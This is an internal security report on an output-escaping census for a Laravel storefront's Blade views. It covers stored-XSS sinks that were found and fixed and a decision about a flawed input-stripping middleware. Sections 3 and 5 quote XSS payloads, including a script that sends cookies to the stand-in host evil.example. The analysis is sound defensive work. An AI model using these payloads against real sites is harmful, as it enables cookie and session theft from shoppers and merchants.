# J43 / `GAP-370` — the output-escaping census, and why the `xss` strip has not been removed

**Date:** 2026-11-30. **Branch:** `ws/p8-j48`. **Nothing is deployed.**

The owner's decision of 2026-11-30, verbatim:

> **J43 — Replace the strip with escaping on output.** Stop mutating stored data: let the input
> through intact and rely on escaping at the point of display. Do it **behind a census proving every
> affected surface escapes on output before removing the strip**, plus tests for the exact strings
> measured. It needs independent review, which the integrator will run.

The census was executed first, as instructed. **Its answer is no**, and this document is that
answer, what was done about the part that is fixable, and the one thing the owner now has to settle
before the strip can go. `App\Http\Middleware\XSS` is **unchanged**.

---

## 1. The answer, in one table

| | |
|---|---|
| Blade files in the three rendered trees | **1,402** |<!-- 1,401 -> 1,402 on 2026-12-05, lane S-FRONT's Phase 03 storefront-visibility slice (the `P03-MP-01`/`GAP-117` merchant-facing residual): ONE first-party merchant view, `resources/views/setting/partials/storefront_visibility.blade.php`, the SEO tab's read-only statement of what the store actually publishes -- its robots directive, its sitemap address and URL count, and its hreflang set. ZERO raw prints, established two ways rather than inferred from the other figures: the whole file was read (every interpolation is `{{ }}`, every URL sits in a `dir="ltr"` element, and the only `{{--` matches are its own comment delimiters), and `Census::scannableFiles()` does not list it, which is the census's own answer to the same question. ALL SIX figures were re-measured in ONE pass by calling the census helper on this tree rather than read off successive failing runs -- 1,402 / 503 / 2,379 / 377 / 2,002, with Form::/Html:: at 1,906 -- so the other five did NOT move. FOUND BY THE LANE'S OWN FULL `--testsuite=Unit` RUN AND NOT BY ITS PER-SLICE SET, the sixth instance of the shape recorded in this cell: `tests/Unit/Security` is in no storefront lane's slice list, so a green per-slice selection and a green Contract suite were both consistent with this ratchet being red. --><!-- 1,385 -> 1,390 on 2026-12-05, `PRD-003`/`PRD-006` (product collections and per-product customisations): FIVE first-party Blade files, and unlike every rise above, THREE of them hold raw prints -- so this is the first entry in this table that cannot say "the other figures did not move". ALL SIX were re-measured in ONE pass by calling the census helper on this tree: 1,390 / 503 / 2,379 / 377 / 2,002, with Form::/Html:: at 1,906. The three rises of +23 are THE SAME 23 SITES: every raw print these screens add is a `{!! Form::... !!}` call, dispositioned by shape as "laravelcollective/html: values and attributes through e()" and measured per site through `safeReason()` rather than inferred from the 377 standing still -- so the inventory below needs no new entry. The views are `resources/views/product_collection/{index,create,edit,_form}.blade.php` and `resources/views/product_customisation/index.blade.php`; every interpolation outside the form builder is `{{ }}` over a merchant-written value (a collection name, a product name, a customisation label, a colour value). --><!-- 500 -> 503 on 2026-12-05, `PRD-003`/`PRD-006` (product collections and per-product customisations): FIVE first-party Blade files, and unlike every rise above, THREE of them hold raw prints -- so this is the first entry in this table that cannot say "the other figures did not move". ALL SIX were re-measured in ONE pass by calling the census helper on this tree: 1,390 / 503 / 2,379 / 377 / 2,002, with Form::/Html:: at 1,906. The three rises of +23 are THE SAME 23 SITES: every raw print these screens add is a `{!! Form::... !!}` call, dispositioned by shape as "laravelcollective/html: values and attributes through e()" and measured per site through `safeReason()` rather than inferred from the 377 standing still -- so the inventory below needs no new entry. The views are `resources/views/product_collection/{index,create,edit,_form}.blade.php` and `resources/views/product_customisation/index.blade.php`; every interpolation outside the form builder is `{{ }}` over a merchant-written value (a collection name, a product name, a customisation label, a colour value). --><!-- 2,356 -> 2,379 on 2026-12-05, `PRD-003`/`PRD-006` (product collections and per-product customisations): FIVE first-party Blade files, and unlike every rise above, THREE of them hold raw prints -- so this is the first entry in this table that cannot say "the other figures did not move". ALL SIX were re-measured in ONE pass by calling the census helper on this tree: 1,390 / 503 / 2,379 / 377 / 2,002, with Form::/Html:: at 1,906. The three rises of +23 are THE SAME 23 SITES: every raw print these screens add is a `{!! Form::... !!}` call, dispositioned by shape as "laravelcollective/html: values and attributes through e()" and measured per site through `safeReason()` rather than inferred from the 377 standing still -- so the inventory below needs no new entry. The views are `resources/views/product_collection/{index,create,edit,_form}.blade.php` and `resources/views/product_customisation/index.blade.php`; every interpolation outside the form builder is `{{ }}` over a merchant-written value (a collection name, a product name, a customisation label, a colour value). --><!-- 1,979 -> 2,002 on 2026-12-05, `PRD-003`/`PRD-006` (product collections and per-product customisations): FIVE first-party Blade files, and unlike every rise above, THREE of them hold raw prints -- so this is the first entry in this table that cannot say "the other figures did not move". ALL SIX were re-measured in ONE pass by calling the census helper on this tree: 1,390 / 503 / 2,379 / 377 / 2,002, with Form::/Html:: at 1,906. The three rises of +23 are THE SAME 23 SITES: every raw print these screens add is a `{!! Form::... !!}` call, dispositioned by shape as "laravelcollective/html: values and attributes through e()" and measured per site through `safeReason()` rather than inferred from the 377 standing still -- so the inventory below needs no new entry. The views are `resources/views/product_collection/{index,create,edit,_form}.blade.php` and `resources/views/product_customisation/index.blade.php`; every interpolation outside the form builder is `{{ }}` over a merchant-written value (a collection name, a product name, a customisation label, a colour value). --><!-- 1,393 -> 1,394 on 2026-12-05, the `m-reviews` integration merge: the ONE view the `CUST-005` note immediately below describes, re-measured on the merged tree. The lane read 1,385 -> 1,386 correctly against its own branch and said so rather than guessing at the integration; 1,394 is what `UnescapedOutputCensus::bladeFiles()` returns here. Its own reading is kept below unedited, because the evidence that the file holds no raw print is the lane's, and only the integer is mine. All five other figures unchanged, re-measured in the same run: 500, 2,356, 377, 1,979, 1,883. --><!-- 1,385 -> 1,386 on 2026-12-05, `CUST-005`: ONE first-party view, `resources/views/front_end/common/product/reviews.blade.php`, the shopper's per-review list on the storefront product page (the surface that rendered only an average_rating figure and no review at all). ZERO raw prints -- and its FIRST draft measured as holding one, which is the finding worth keeping: the view's own docblock said "the raw echo form must never appear in this file" with the delimiters spelled out, and this census is a text scan over Blade sources, so the sentence FORBIDDING the construct counted as the construct. CLAUDE.md §3 records the same trap eight times in three syntaxes and its instruction is to reword the comment rather than add the file to an exception list; the view now names the form in words. All five other figures re-measured to completion in one pass on the reworded tree: 500, 2,356, 377, 1,979, 1,883 -- unchanged. --><!-- 1,387 -> 1,393 on 2026-12-05, the `c-inv` integration merge (`INV-002`/`INV-003`/`INV-006`/`ORD-003`/`ORD-005`/`ORD-009`): SIX first-party views -- the stock-levels screen (`inventory/index`), the warehouse transfer form (`warehouses/partials/transfer-form`), the order follow-up centre (`order/follow-up`), the two in-place order edit partials (`order/partials/delivery-detail-edit` and `order/partials/note-edit`) and the cart line-availability partial (`front_end/partials/cart-line-availability`). THE TWO SIDES OF THIS MERGE BOTH SAID 1,387 AND BOTH WERE WRONG ABOUT THE MERGED TREE, which is the sharpest instance of this cell's standing rule so far: each lane had added SIX views to a base of 1,381, so each measured 1,387 correctly for its own tree, and the two sets of six are disjoint. Agreeing figures are not corroboration. An integrator who read the match as "no conflict here" would have shipped a count six short, and had the two lanes touched different lines git would not have raised a conflict at all. 1,393 was MEASURED by calling `UnescapedOutputCensus::bladeFiles()` on the merged checkout. NONE of the six holds a raw print -- each was read rather than inferred from the other figures -- so the other five figures did not move, and all five were re-measured to completion in one pass on the merged tree: 500, 2,356, 377, 1,979, 1,883. --><!-- 1,385 -> 1,387 on 2026-12-05, the `f-mkt` integration merge (`MKT-001`): the two first-party views of the marketing overview screen, `resources/views/marketing/overview.blade.php` and `resources/views/marketing/_marketing_link.blade.php`. MEASURED ON THE MERGED TREE by calling `UnescapedOutputCensus::bladeFiles()` there, not summed -- the same discipline the cell below records, and this is the fourth consecutive merge in which it was the only way to get a true number. TWO THINGS THIS ENTRY ADDS TO THAT RULE. (a) THE LANE WROTE THE ATTRIBUTION AND LEFT THE FIGURE, deliberately and on instruction, which is the division of labour that works: the lane is the only party that can say what its files contain, and the integrator is the only party whose tree has the right count. The ratchet docblock in `UnescapedOutputCensusTest` therefore carries the lane's own reading of both views -- thirteen prints, every one `{{ }}`, zero raw -- written while the files were still uncommitted, and only the integer came from here. (b) ATTRIBUTION WAS MEASURED AGAINST THE MERGE BASE, NOT AGAINST OURS. A two-headed `git diff HEAD MERGE_HEAD` reports every file the other branch simply does not have as a deletion, so it credited this merge with removing four views it keeps (three `channels/` and one `order/partials/`) and would have made this delta read -2 against a measured +2. The five other figures were re-measured to completion on the merged tree in one pass and none moved: 500, 2,356, 377, 1,979, 1,883. --><!-- 1,381 -> 1,385 on 2026-12-05, SETTLED IN A MERGE BECAUSE TWO LANES MOVED IT AT ONCE AND BOTH WERE RIGHT. The returns lane measured 1,382 for one view and the channels lane 1,384 for three, from the same base; neither number is true of the merged tree. 1,385 was MEASURED by calling `UnescapedOutputCensus::bladeFiles()` on the merged checkout rather than by adding the two deltas -- a sum is only correct when the sets are disjoint, and nothing had established that. It agreed this time. Both lanes' own readings are kept below, unedited, because each is the evidence that its own files hold no raw print. All five other figures re-measured to completion on the merged tree in one pass: 500, 2,356, 377, 1,979, 1,883 -- unchanged. --><!-- THE RETURNS LANE'S READING: 1,381 -> 1,382 on 2026-12-04, the RET-003/RET-004 exchange UI: ONE first-party view, `resources/views/order/partials/exchange-record.blade.php`, the read-only record of the exchanges held against an order. ZERO raw prints -- checked, not assumed: every one of its interpolations is `{{ }}`, the figures through `number_format()` and the labels through `__()`, and its only `{{--` matches are its own comment delimiters. So the other five figures did NOT move, and all five were re-measured in one pass rather than read off successive failing runs, which is the mistake this cell already records three times: 500, 2,356, 377, 1,979 and 1,883 unchanged. FOUND BY THE LANE'S OWN FULL UNIT RUN AND NOT BY ITS PER-SLICE SET, which is the fourth instance of the shape in this cell and worth one more line: `tests/Unit/Security` is in no returns-or-commerce lane's slice list, so a 5,249-test Feature regression over every directory the change touched, a green Contract suite and three revert checks were all consistent with this ratchet being red. The only instrument that could see it was `--testsuite=Unit`. --><!-- 1,381 -> 1,384 on 2026-12-04, `P04-CH-01`: the three views of the merchant sales-channel screen (`resources/views/channels/{index,rules,unavailable}.blade.php`), which is the merchant-facing surface the traceability row named as the residual once all five section 04-G obligations were built. NONE of the three holds a raw print -- each was grepped for `{!!`, `<?=` and `<?php echo` rather than inferred from the other figures -- so the other five did not move: 500, 2,356, 377, 1,979 and 1,883 re-measured to completion in one pass. Every merchant-supplied value prints through `{{ }}`, and the store the screen reads is resolved by `App\Support\Channels\MerchantChannelAccess::storeIdFor()` from the authenticated principal, never from a posted `store_id`. --><!-- 1,376 -> 1,381 on 2026-12-04, the `#137` audit: FIVE first-party views added in one change, and NONE of them holds a raw print, so the other five figures did not move -- re-measured to completion in one pass rather than read off successive failing runs, which is the mistake this cell already records: 500, 2,356, 377, 1,979 and 1,883 all unchanged. Four are the storefront section slots that repair five views which were an HTTP 500 for including a partial nobody had written (`front_end/sections/partision/footer_section` and `front_end/sections/homepage/{product_category,review,blog}_section`); each is a Blade comment and nothing else, deliberately, because every including view extends a layout that already renders the footer. The fifth is `resources/views/vendor/pre-order/index.blade.php`, a published override of the PreOrder module's `module:make` stub, whose own `@extends` names a namespace nothing registers; its three prints are all `{{ __() }}`. Pinned by `Tests\Unit\Ui\StorefrontIncludedViewsResolveTest`, which parses the include GRAPH -- the blind spot that let the 500s ship, since every one of those five views EXISTS and only what they include did not. --><!-- 1,375 -> 1,376 on 2026-12-03, IN A MERGE AND IN NO LANE: `resources/views/platform/official_site_link.blade.php` (`9ce4779d8`, P03-C-02) arrived on the l4-front lane while another lane was moving this same figure to 1,375 for a DIFFERENT file. Each lane's number was correct for its own tree and 1,376 is true only of the two together, so no lane's green suite could have reported it -- the integration-only shape this cell now records for the second time. Zero raw prints, verified by reading the whole file: its only `{{--` match is its own comment delimiter and all five prints are `{{ }}` through `__()`. The other five figures were re-measured to completion on the merged tree and none moved: 500, 2,356, 377, 1,979, 1,883. --><!-- 1,370 -> 1,375 on 2026-12-03: FOUR of the five were already on disk when this cell last read 1,370, and that is the finding. `UnescapedOutputCensusTest`'s integer assertion had been moved to 1374 by `d64973266` while the prose ratchet in the same method went on asserting that this cell contained `1,370` -- so the check that exists to keep this number honest was keyed on the stale literal and passed. The fifth file is `resources/views/vendor/marketing/appointments/index.blade.php` (`7950036ce`, P1-SEC-96's host override), which holds no raw print: its only interpolations are four escaped `{{ Form::... }}` calls. ALL SIX figures were re-measured, not just this one: 500, 2,356, 377, 1,979 and 1,883 are unchanged. The ratchet no longer restates these numbers -- it reads them from its own measurements -- so this cell is now the only place a reader must edit. --><!-- 1,360 -> 1,361 on 2026-12-02: `resources/views/coupon/partials/spend-rule-guard.blade.php`, GAP-525's ONE shared submit guard for the coupon create and edit forms, which had a divergent copy each. Zero raw prints -- checked, not assumed: its only interpolation is a `json_encode()` of the spend rule's client contract inside an attribute, and its script writes every merchant-visible string with `textContent`, deliberately, because the message comes from the translation files -- so 497, 2,357, 378 and 1,979 did NOT move. The commit that added the file did not bump this figure and the branch carried a red ratchet for two commits until the lane's own full Unit run reported it: the third time this exact thing is recorded in this cell. --><!-- 1,359 -> 1,360 on 2026-12-01: `resources/views/superadmin/support_access_queue.blade.php`, the OPERATOR half of SUPPORT-004/SUPPORT-005 (the request and approval queue). Zero raw prints -- checked, not assumed -- so 497, 2,357, 378 and 1,979 did NOT move. --><!-- 1,358 -> 1,359 on 2026-12-01: `ed8e7f501` (SUPPORT-004's navigation entry point) added `resources/views/components/ss/support-access-link.blade.php` without bumping this figure, which left `UnescapedOutputCensusTest` RED on the dev branch until another workstream's run reported it. The component holds ZERO raw prints -- checked, not assumed -- so the 497, 2,357, 378 and 1,979 figures did NOT move. --><!-- 1,386 -> 1,387 on 2026-12-05, lane C-INV's `ORD-005` note-edit slice: ONE first-party merchant view, `resources/views/order/partials/note-edit.blade.php`, the author's in-place correction form and the "edited" marker on the order detail screen. ZERO raw prints -- checked by reading the whole file, not inferred: every interpolation is `{{ }}`, the note text included, and the only `{{--` matches are its own comment delimiters -- so the other five figures did not move: 500, 2,356, 377, 1,979 and 1,883. THIS IS THE SAME LANE AS THE CELL BELOW AND IT HAPPENED AGAIN, which is the point worth recording rather than the file: the lane had already paid this cost once, four commits deep, and still did not bump the figure in the commit that added the view -- because the only instrument that can see it is a full Unit run, and a slice's own green suite cannot. The honest remedy is the one this lane now follows: run the whole Unit suite before reporting, not a per-slice selection. --><!-- 1,381 -> 1,386 on 2026-12-05, lane C-INV's Phase 04 inventory and order slices: FIVE first-party merchant/storefront views in four commits -- `warehouses/partials/transfer-form` (`INV-003`), `front_end/partials/cart-line-availability` (`INV-006`), `inventory/index` (`INV-002`), `order/follow-up` (`ORD-009`) and `order/partials/delivery-detail-edit` (`ORD-005`). NONE holds a raw print -- checked by reading each file, not inferred -- so the other five figures did not move: 500, 2,356, 377, 1,979 and 1,883, re-measured to completion in one pass rather than read off successive failing runs, which is the mistake this cell already records three times. THE LANE ADDED ALL FIVE WITHOUT BUMPING THIS FIGURE AND ONLY ITS FIRST FULL Unit RUN REPORTED IT, four commits later -- the fourth instance recorded here, and the reason is always the same: a per-slice test selection cannot see a repository-wide census. --><!-- 1,376 -> 1,381 on 2026-12-04, the `#137` audit: FIVE first-party views added in one change, and NONE of them holds a raw print, so the other five figures did not move -- re-measured to completion in one pass rather than read off successive failing runs, which is the mistake this cell already records: 500, 2,356, 377, 1,979 and 1,883 all unchanged. Four are the storefront section slots that repair five views which were an HTTP 500 for including a partial nobody had written (`front_end/sections/partision/footer_section` and `front_end/sections/homepage/{product_category,review,blog}_section`); each is a Blade comment and nothing else, deliberately, because every including view extends a layout that already renders the footer. The fifth is `resources/views/vendor/pre-order/index.blade.php`, a published override of the PreOrder module's `module:make` stub, whose own `@extends` names a namespace nothing registers; its three prints are all `{{ __() }}`. Pinned by `Tests\Unit\Ui\StorefrontIncludedViewsResolveTest`, which parses the include GRAPH -- the blind spot that let the 500s ship, since every one of those five views EXISTS and only what they include did not. --><!-- 1,375 -> 1,376 on 2026-12-03, IN A MERGE AND IN NO LANE: `resources/views/platform/official_site_link.blade.php` (`9ce4779d8`, P03-C-02) arrived on the l4-front lane while another lane was moving this same figure to 1,375 for a DIFFERENT file. Each lane's number was correct for its own tree and 1,376 is true only of the two together, so no lane's green suite could have reported it -- the integration-only shape this cell now records for the second time. Zero raw prints, verified by reading the whole file: its only `{{--` match is its own comment delimiter and all five prints are `{{ }}` through `__()`. The other five figures were re-measured to completion on the merged tree and none moved: 500, 2,356, 377, 1,979, 1,883. --><!-- 1,370 -> 1,375 on 2026-12-03: FOUR of the five were already on disk when this cell last read 1,370, and that is the finding. `UnescapedOutputCensusTest`'s integer assertion had been moved to 1374 by `d64973266` while the prose ratchet in the same method went on asserting that this cell contained `1,370` -- so the check that exists to keep this number honest was keyed on the stale literal and passed. The fifth file is `resources/views/vendor/marketing/appointments/index.blade.php` (`7950036ce`, P1-SEC-96's host override), which holds no raw print: its only interpolations are four escaped `{{ Form::... }}` calls. ALL SIX figures were re-measured, not just this one: 500, 2,356, 377, 1,979 and 1,883 are unchanged. The ratchet no longer restates these numbers -- it reads them from its own measurements -- so this cell is now the only place a reader must edit. --><!-- 1,360 -> 1,361 on 2026-12-02: `resources/views/coupon/partials/spend-rule-guard.blade.php`, GAP-525's ONE shared submit guard for the coupon create and edit forms, which had a divergent copy each. Zero raw prints -- checked, not assumed: its only interpolation is a `json_encode()` of the spend rule's client contract inside an attribute, and its script writes every merchant-visible string with `textContent`, deliberately, because the message comes from the translation files -- so 497, 2,357, 378 and 1,979 did NOT move. The commit that added the file did not bump this figure and the branch carried a red ratchet for two commits until the lane's own full Unit run reported it: the third time this exact thing is recorded in this cell. --><!-- 1,359 -> 1,360 on 2026-12-01: `resources/views/superadmin/support_access_queue.blade.php`, the OPERATOR half of SUPPORT-004/SUPPORT-005 (the request and approval queue). Zero raw prints -- checked, not assumed -- so 497, 2,357, 378 and 1,979 did NOT move. --><!-- 1,358 -> 1,359 on 2026-12-01: `ed8e7f501` (SUPPORT-004's navigation entry point) added `resources/views/components/ss/support-access-link.blade.php` without bumping this figure, which left `UnescapedOutputCensusTest` RED on the dev branch until another workstream's run reported it. The component holds ZERO raw prints -- checked, not assumed -- so the 497, 2,357, 378 and 1,979 figures did NOT move. --><!-- 497 -> 500 on 2026-12-02: `resources/views/vendor/campaigns/payment/{Powertranz,nmi}.blade.php` each print `Form::close()`, inherited verbatim from the vendored view each one forks rather than written here, and `resources/views/product/partials/business-type-template.blade.php` reaches the pre-filter without surviving comment stripping. --><!-- 2,354 -> 2,356 on 2026-12-02 at integration: the two inherited `Form::close()` prints named in the row above. Both are SAFE BY SHAPE, so the 377 needing a disposition did NOT move and the inventory needs no edit; safe by shape rose 1,977 -> 1,979 with them. --><!-- 2,356 -> 2,354 on 2026-12-02 (GAP-521): two `{!! Form::label('', ...) !!}` sites left `resources/views/product/show.blade.php` -- the captions that looked like the names of its two stock choice sets and, rendering `<label for="">`, named nothing. Both were SAFE BY SHAPE, so the 377 needing a disposition did NOT move and the inventory below needs no edit; safe by shape fell 1,979 -> 1,977 with them. --><!-- 1,977 -> 1,979 on 2026-12-02 at integration; see the row above. --><!-- 1,979 -> 1,977 on 2026-12-02 (GAP-521); see the row above. -->
| …of which hold a raw print at all | **503** |<!-- 497 -> 500 on 2026-12-02: `resources/views/vendor/campaigns/payment/{Powertranz,nmi}.blade.php` each print `Form::close()`, inherited verbatim from the vendored view each one forks rather than written here, and `resources/views/product/partials/business-type-template.blade.php` reaches the pre-filter without surviving comment stripping. --><!-- THESE THREE ROWS WERE MISSING FROM THE INTEGRATION BRANCH AND ARE RESTORED HERE, 2026-12-05. An earlier merge in this batch kept their COMMENT CHAINS -- appended to the Blade row above -- and dropped the three row LINES themselves, so the table silently stated three fewer facts than it had. Nothing could have caught it: `UnescapedOutputCensusTest`'s derived prose ratchet reads the BLADE figure out of this file and re-measures the other five itself, so a row that stops existing is invisible to it, exactly as the five assertions an unclosed comment swallowed in the same batch were invisible to `php -l`. It surfaced only because the a-price lane branched before the loss and git raised the structure as a conflict. All four figures below are MEASURED on this merged tree. -->
| raw-print sites (`{!! !!}`, `<?=`, `<?php echo`) | **2,379** |<!-- 2,354 -> 2,356 on 2026-12-02 at integration: the two inherited `Form::close()` prints named in the row above. Both are SAFE BY SHAPE, so the 377 needing a disposition did NOT move and the inventory needs no edit; safe by shape rose 1,977 -> 1,979 with them. --><!-- 2,356 -> 2,354 on 2026-12-02 (GAP-521): two `{!! Form::label('', ...) !!}` sites left `resources/views/product/show.blade.php` -- the captions that looked like the names of its two stock choice sets and, rendering `<label for="">`, named nothing. Both were SAFE BY SHAPE, so the 377 needing a disposition did NOT move and the inventory below needs no edit; safe by shape fell 1,979 -> 1,977 with them. -->
| safe by shape (`Form::`/`Html::`, `e()`, `RichText::clean()`, a translated literal, a paginator render) | **2,002** |<!-- 1,977 -> 1,979 on 2026-12-02 at integration; see the row above. --><!-- 1,979 -> 1,977 on 2026-12-02 (GAP-521); see the row above. -->
| named in the inventory with a disposition | **377** |
| **of those, the 141 that render typed input without escaping it** | **141** |
| …accidental, no design reason | **0** — six were found and all six are closed |
| …the rich-text feature, by design (`R`) | **19** |
| …code the merchant or operator supplies on purpose (`C`) | **59** |
| …a vendored module's own sink (`M`) | **63** |

The remaining 236 dispositions are the ones that do escape, or that print nothing anybody typed:
`T` 71 (a theme setting, refused at the writer), `E` 46 (escaped where the value is built), `V` 34
(a rendered Blade view whose own prints are in this census), `J` 30 (`json_encode` into a script),
`L` 30 (a library's own markup), `S` 15 (a server-made value) and `F` 10 (a flashed message). Every
one of these figures is asserted in `UnescapedOutputCensusTest::test_the_totals_this_file_states_are_the_measured_ones`.

The census is executable: `tests/Unit/Security/UnescapedOutputCensusTest` over
`tests/Support/Security/UnescapedOutputCensus`. Every figure above is asserted there, in both
directions — a new raw print with no disposition fails it, and so does an inventory entry that no
longer prints raw. The exact test and assertion counts are in §9, from the run, rather than quoted
here where they would go stale on the next assertion added.

---

## 2. How it was built, and the three ways it could have been wrong

**The safe set is enumerated, not the dangerous one.** CLAUDE.md §3: a list of dangerous spellings
is always short by the one nobody thought of — a concatenation census keyed on `'literal' . $var`
reported one dynamic raw-SQL site where there were fifteen. So `UnescapedOutputCensus::safeShapes()`
whitelists the expression shapes that are safe *because of what they are*, and every other
expression is unsafe **by default** and has to be named with a disposition. `{!! $review->description !!}`
could not pass by looking like its neighbours.

**All three rendered trees, and both spellings.** `resources/views/`, `themes/` (whose views win via
`Theme::set()` → `prependLocation()`) and `packages/workdo/` — which must not be edited but is
rendered. Both `{!! !!}` and the PHP short echo, because `NoRawShortEchoInPanelViewsTest` records a
first census that counted `{!!` alone and missed the store's colour being printed into the admin
layout's `<style>`.

**A census that reads comments bit while this one was being written.** The first draft reported a
site with an **empty expression** in `components/ss/chip.blade.php`, because a PHP comment there
explains that *"the value is numeric via `round()`, so `{!! !!}` carries no injection"* — the census
had found the sentence saying the site was safe. The source is now read through
`Tests\Support\StripsSourceComments`, the shared stripper, rather than a tenth private copy of one.

**Teeth, proved both ways.** A throwaway view printing `{!! $product->name !!}` was reported by name;
the same print inside a `{{-- --}}` comment was not. Mutation: four of five killed (drop a view
tree, drop the `<?=` spelling, whitelist any bare variable as safe, bypass the comment stripper).
The survivor is equivalent on this tree — widening the translation rule to accept a variable key
changes nothing, because no site has that shape.

**What it deliberately does not cover**, because two ratchets already do and two lists cannot both
stay true: a yajra DataTable's `rawColumns()` (`tests/Unit/Security/DataTableRawColumnsTest`, 73 raw
cells each with a stated reason) and markup built in PHP and handed to a view (`PosController`,
`MenuBuilderEscapesStoredValuesTest`, `ReportChartsEscapeSeriesNamesTest`). `@json(...)` is not a
raw print: Blade compiles it with `JSON_HEX_TAG|JSON_HEX_AMP|JSON_HEX_APOS|JSON_HEX_QUOT`.

---

## 3. The four defects the census found, all closed

None of the four is *caused* by the strip, and none of them was *prevented* by it — see §5. Each is
a live stored-XSS path in its own right, fixed with a failing test first in
`tests/Feature/Security/StorefrontFreeTextEscapingTest`.

| # | sink | who writes it | who reads it |
|---|---|---|---|
| 1 | `themes/stylique/views/main_file.blade.php` printed `$review->description` raw | a **shopper**, through `POST api/{slug}/add-review` (`ApiController::add_review()`), or the merchant through a plain `Form::textarea` | every visitor to the store's **home page** |
| 2 | `themes/techzonix/views/main_file.blade.php` printed the same column raw | the same | the same |
| 3 | `resources/views/front_end/pages/faq.blade.php` printed `$detail->answer` raw | the merchant or staff, through `Form::textarea` | every visitor to the FAQ page |
| 4 | `App\Models\ProductVariant::variantlist()` concatenated a `ProductAttribute::name` and a variant value into `<p><strong>` with no escaping | the merchant or any staff member holding the attribute permission | shoppers, in the cart, the cart sidebar, the checkout, the order detail, the order-list filter and the refund page — and the merchant, in their own order detail |

**`themes/greentic` prints the identical review column with `{{ }}`.** That is both the evidence that
1 and 2 are an accident rather than a rich-text decision, and the shape of the fix. `config('theme.active')`
is **stylique**, so a store with an empty `theme_id` renders the affected copy (CLAUDE.md §6).

**Measured before the fix**, by the test, not by reading:

```
<div class="cart-variable"><p><strong><img src=x onerror=confirm(1)>:</strong> <img src=x onerror=confirm(1)></p></div>
```

**Number 4's escape is in the helper, not in the views**, for the reason `CategoryTreeEscapingTest`
gives for `buildCategoryTree()`: the returned string is part markup by design, so a view cannot
escape it without printing `<strong>` as text in every cart — and the helper is the only place that
reaches the two vendored `SkipCart` views, which must not be edited.

---

## 4. What is left, and why it is not an escaping bug

The 141 sites that still render typed input without escaping it are **three design decisions**:

**`R` — rich text (19 sites).** A product's `description`, `specification` and `detail`, a CMS
page's `page_content`, a blog's `content` and `short_description`, the `summernote` sections of the
terms and privacy pages, the e-mail templates' `$content` and `$mail_header`, and the bank-transfer
instructions on an order. The product edits these with a rich-text editor and renders them as HTML.
This is `P1-SEC-80 §h` finding **C-5**, already recorded as *"the owner's decision, next to
`storecss`/`storejs`"*: `RichText::clean()` exists and is used only for support tickets.

**`C` — code the merchant or operator supplies on purpose (59 sites).** `storecss`, `storejs`,
`admin_css`, `admin_js`, the pixel/analytics snippets printed by `<?= $script ?>` in all four
storefront layouts, `custom_html` in twenty-one Marketing card themes, and the Tawk.to and Wizzchat
widget snippets. A control here is a product decision about whether merchants may inject code at
all, not an escaping fix. **And the strip is actively harmful on these**: a merchant's own
JavaScript containing `alert(` or `javascript:` is silently mangled, which breaks their storefront
with no error.

**`M` — a vendored module's own sink (63 sites).** `Helpdesk` ticket and reply descriptions (the
host's own overrides under `resources/views/vendor/helpdesk/` do use `RichText::clean()`),
`LandingPage`'s operator-written marketing prose, `Marketing`'s appointment and contact notes,
`ProductCompare` and `ProductCatelog` product descriptions. These are in `packages/workdo/` and must
not be edited; a host-side override is the only route. **These sites are not gated by activation (see
`docs/security/J43-DISPOSITION-M-CORRECTION.md`). For the 49 `LandingPage` sites the control is
the WRITER, not the renderer: `GAP-391` made every one of that module's 258 unclassified routes
`operator` in `App\Support\ModuleRouteManifest`, so only the platform operator can put text into
these rows. That is an authorization control over who may write platform content, NOT an escaping
control, and the escaping question for these sites stays open with the rest of `M`.**

**AND THE OTHER 14 NOW HAVE ONE STATEMENT EACH, measured —
`docs/security/J43-DISPOSITION-M-CONTAINMENT.md`.** The correction document said in as many words
that the 16 non-`LandingPage` `M` sites had NOT been measured and that *"each of those 16 needs its
own containment statement, or none"*. Reading them found four shadowed by the host's own Helpdesk
override views, two that are outgoing MAIL BODIES and no page at all, two within-tenant notes behind
a panel session and a `store-row:` ownership rule, three IMAP message bodies whose only reader is the
merchant who configured the mailbox, one sink with no column and no writer anywhere in the
repository, two operator-written landing sections of the same shape as the 49 — **and two with no
containment at all, which this change fixes and re-dispositions `E`**: the Marketing card theme that
printed a store's sub-title as markup on an unauthenticated page while eighteen of its twenty
siblings escape it (the other two do not print the column), and `ProductBarCode`'s stored barcode COLOUR, which the package's own builder wrote into a
`style` attribute on the storefront cart. That is why `M` is 63 and not 65, and why this class had
to be read site by site rather than counted.

**`T` — theme settings (71 sites) do NOT block**, and the distinction matters. They are printed raw,
but they are **refused at the writer**: `ThemeConfigurationService::writeSettings()` runs
`App\Support\Theme\ThemeSettingValidator`, which rejects markup, event handlers and executable URL
schemes per the type the theme declares for the field. The control there is the writer, and it is a
different control from the strip — removing the strip does not touch it.

---

## 5. The strip is not what protects any of them

Measured, executed in `UnescapedOutputCensusTest`:

- `XSS::STRIPPED_SUBSTRINGS` is `['&lt;', '&gt;', 'javascript', 'alert']`, applied with
  `str_replace` — **case-sensitive**, and the two entity needles are **dead code**, because
  `htmlspecialchars_decode()` runs first and leaves no `&lt;` to match.
- Six real payloads reach the page **byte-for-byte unchanged** today:
  `<img src=x onerror=confirm(1)>`, `<svg onload=print()>`, `<a href="JavaScript:confirm(1)">`,
  `<script>fetch("//evil.example?c="+document.cookie)</script>`, `<img src=x onerror=Alert(1)>`.
- On one shape the middleware is **worse than nothing**:
  `&lt;iframe srcdoc="&lt;script&gt;confirm(1)&lt;/script&gt;"&gt;` is stored as
  `<iframe srcdoc="<script>confirm(1)</script>">`. The component named `XSS` manufactures the
  injection. `&lt;script&gt;alert(1)&lt;/script&gt;` is stored as `<script>(1)</script>` — the tags
  live, the word `alert` deleted.

So at every `R`, `C` and `M` site the exposure is identical with or without the strip. What the
strip changes is an attacker's **spelling**, not their capability — which is why its removal is a
decision about stored data rather than a security regression, and why §3's four sinks are findings
in their own right and were not "masked" by it.

---

## 6. Why the strip was not removed, and the one thing the owner has to settle

The owner's condition is *"a census proving every affected surface escapes on output"*. As worded it
**cannot be satisfied**, and no amount of view editing will change that: this product renders
merchant rich text and merchant-supplied code as HTML **on purpose**. The accidental surfaces are
closed; the by-design ones are a feature.

So J43 needs one ruling, and it is narrow:

> **Are the rich-text feature (`R`), merchant- and operator-supplied code (`C`) and the vendored
> module sinks (`M`) excluded from "every affected surface"?**

- **If yes** — the precondition is met and the removal is mechanical; §7 is the recipe.
- **If no** — the strip stays, and the work that would close them is *not* a J43 change: it is a
  sanitiser on the rich-text writers (C-5), a decision about whether merchants may supply code at
  all, and a host-side override per vendored module. Each is larger than this task and two are
  product decisions.

